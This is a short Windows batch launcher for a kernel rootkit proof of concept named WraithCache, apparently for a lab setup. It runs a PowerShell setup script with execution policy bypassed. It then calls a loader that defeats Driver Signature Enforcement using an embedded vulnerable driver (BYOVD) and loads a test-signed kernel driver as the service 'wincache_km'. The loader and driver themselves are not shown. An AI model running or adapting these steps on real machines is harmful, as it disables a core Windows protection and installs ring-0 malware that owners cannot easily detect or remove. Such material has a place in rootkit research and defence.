@echo off
cd /d C:\UmbraLab\km
cls
echo ============================================================================
echo   WraithCache  -  ring-0 rootkit PoC    Windows 11 x64  build 26300
echo ============================================================================
echo.
echo  [1] lab setup: service + policy (State=0)
powershell -NoProfile -ExecutionPolicy Bypass -File C:\UmbraLab\km\poc_setup.ps1
echo.
echo  [2] DSE bypass (embedded BYOVD) + load of the test-signed driver
echo      DseLoaderP.exe --svc wincache_km
echo ----------------------------------------------------------------------------
DseLoaderP.exe --svc wincache_km
echo ----------------------------------------------------------------------------
sc query wincache_km
